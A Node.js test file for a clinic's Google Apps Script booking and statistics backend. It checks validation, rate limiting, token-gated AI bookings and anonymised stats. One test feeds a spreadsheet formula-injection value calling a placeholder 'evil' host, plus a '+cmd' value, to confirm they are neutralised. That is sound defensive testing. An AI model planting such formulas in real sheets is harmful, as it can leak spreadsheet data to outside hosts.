// Run: node --test apps-script/test/
// Loads Code.gs with fake Google services and checks the booking and statistics logic.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const vm = require('node:vm');

function load(props = {}) {
  const appended = [];
  const cache = new Map();
  const sheet = { appendRow: (r) => appended.push(r), getLastRow: () => 1 + appended.length };
  const ctx = {
    console,
    SpreadsheetApp: {
      getActive: () => ({ getSheetByName: (n) => (n === 'Bookings' ? sheet : null), getUrl: () => 'https://sheet' }),
    },
    PropertiesService: { getScriptProperties: () => ({ getProperty: (k) => props[k] ?? null }) },
    CacheService: { getScriptCache: () => ({ get: (k) => cache.get(k) ?? null, put: (k, v) => cache.set(k, v) }) },
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
    Utilities: { formatDate: (d) => d.toISOString().slice(2, 10).replace(/-/g, '') },
    Session: { getScriptTimeZone: () => 'Asia/Kuala_Lumpur' },
    MailApp: { sendEmail: () => { ctx.mails = (ctx.mails || 0) + 1; } },
    ContentService: { createTextOutput: (s) => ({ s, setMimeType() { return this; } }), MimeType: { JSON: 'json' } },
  };
  vm.createContext(ctx);
  vm.runInContext(fs.readFileSync(path.join(__dirname, '..', 'Code.gs'), 'utf8'), ctx);
  return { ctx, appended };
}

const now = new Date('2026-12-09T10:00:00Z');
const plain = (x) => JSON.parse(JSON.stringify(x));   // objects from the sandbox have their own prototypes
const ok = { name: 'Aina', phone: '011-2866 8276', pet: 'Milo', species: 'Cat', service: 'Vaccination', date: '2026-12-12', notes: '' };

test('website booking is saved as a new row', () => {
  const { ctx, appended } = load({ NOTIFY_EMAIL: 'clinic@example.com' });
  const r = ctx.saveBooking_({ ...ok }, now);
  assert.equal(r.ok, true);
  assert.match(r.id, /^VOC-261209-[A-Z2-9]{4}$/);
  assert.equal(appended.length, 1);
  const row = appended[0];
  assert.deepEqual(plain(row.slice(2, 11)), ['Website', 'Aina', '011-2866 8276', 'Milo', 'Cat', 'Vaccination', '2026-12-12', '', 'New']);
  assert.equal(ctx.mails, 1);
});

test('formulas are neutralised and fields are capped', () => {
  const { ctx } = load();
  const b = ctx.cleanBooking_({ ...ok, name: '=IMPORTXML("http://evil","//a")', notes: 'x'.repeat(5000), pet: '+cmd' }, false);
  assert.equal(b.name.startsWith("'="), true);
  assert.equal(b.pet, "'+cmd");
  assert.equal(b.notes.length, 1000);
});

test('missing name or phone is rejected, bad date dropped', () => {
  const { ctx, appended } = load();
  assert.equal(ctx.saveBooking_({ ...ok, name: '' }, now).ok, false);
  assert.equal(ctx.saveBooking_({ ...ok, phone: '12' }, now).ok, false);
  assert.equal(ctx.cleanBooking_({ ...ok, date: 'next week' }, false).date, '');
  assert.equal(appended.length, 0);
});

test('honeypot submissions are silently ignored', () => {
  const { ctx, appended } = load();
  assert.equal(ctx.saveBooking_({ ...ok, website: 'http://spam' }, now).ok, true);
  assert.equal(appended.length, 0);
});

test('the same phone is limited to 5 requests per 10 minutes', () => {
  const { ctx, appended } = load();
  const results = Array.from({ length: 7 }, () => ctx.saveBooking_({ ...ok }, now).ok);
  assert.deepEqual(results, [true, true, true, true, true, false, false]);
  assert.equal(appended.length, 5);
});

test('AI server bookings need the shared token to set their source', () => {
  const { ctx, appended } = load({ SERVER_TOKEN: 's3cret' });
  ctx.saveBooking_({ ...ok, token: 's3cret', source: 'WhatsApp AI', date: 'Saturday morning' }, now);
  ctx.saveBooking_({ ...ok, token: 'wrong', source: 'WhatsApp AI' }, now);
  assert.equal(appended[0][2], 'WhatsApp AI');
  assert.equal(appended[0][8], 'Saturday morning');     // server may send free-text dates
  assert.equal(appended[1][2], 'Website');
});

test('doPost returns JSON and survives bad input', () => {
  const { ctx } = load();
  assert.deepEqual(JSON.parse(ctx.doPost({ postData: { contents: JSON.stringify(ok) } }).s).ok, true);
  assert.deepEqual(JSON.parse(ctx.doPost({ postData: { contents: '{not json' } }).s), { ok: false, error: 'Bad request' });
});

test('statistics are computed in code, without personal data', () => {
  const { ctx } = load();
  const day = 86400000;
  const row = (daysAgo, species, reason, date, status, phone, source = 'Website') =>
    [new Date(now - daysAgo * day), 'VOC-x', source, 'Owner', phone, 'Pet', species, reason, date, 'notes', status, ''];
  const rows = [
    row(1, 'Cat', 'Vaccination', '2026-12-12', 'New', '0111'),         // Saturday
    row(2, 'Dog', 'Surgery consultation', '2026-12-12', 'Confirmed', '0112'),
    row(3, 'Cat', 'Vaccination', '2026-12-14', 'Completed', '0111'),   // Monday, repeat owner
    row(9, 'Cat', 'Dental care', '', 'No-show', '0113', 'WhatsApp AI'),
    row(10, 'Rabbit', 'Spay / neuter', '2026-11-30', 'Completed', '0114'),
    row(40, 'Dog', 'Vaccination', '2026-10-31', 'Completed', '0115'),
    row(200, 'Dog', 'Old', '2026-05-01', 'Completed', '0116'),         // outside 90-day window
  ];
  const s = ctx.computeStats_(rows, now);
  assert.equal(s.total_bookings_all_time, 7);
  assert.equal(s.last_7_days, 3);
  assert.equal(s.previous_7_days, 2);
  assert.equal(s.last_30_days, 5);
  assert.deepEqual(plain(s.weekly_counts_last_8_weeks_oldest_first), [0, 0, 1, 0, 0, 0, 2, 3]);
  assert.deepEqual(plain(s.by_type_of_pet[0]), { value: 'Cat', count: 3 });
  assert.deepEqual(plain(s.by_reason[0]), { value: 'Vaccination', count: 3 });
  assert.deepEqual(plain(s.by_preferred_weekday[0]), { value: 'Saturday', count: 3 });
  assert.equal(s.repeat_owners, 1);
  assert.equal(s.no_show_rate_percent, 25);   // 1 no-show / (3 completed + 1 no-show)
  assert.equal(s.still_marked_new, 1);
  const json = JSON.stringify(s);
  assert.ok(!json.includes('Owner') && !json.includes('0111') && !json.includes('notes'), 'no personal data');
});

test('anonymous rows for questions contain no names, phones or notes', () => {
  const { ctx } = load();
  const rows = [[now, 'VOC-1', 'Website', 'Aina Binti Ali', '0112866', 'Milo', 'Cat', 'Vaccination', '2026-12-12', 'cough since Monday', 'New', '']];
  const out = ctx.anonymousRows_(rows).join('\n');
  assert.ok(!/Aina|0112866|Milo|cough/.test(out));
  assert.match(out, /Website \| Cat \| Vaccination \| 2026-12-12 \| New/);
});
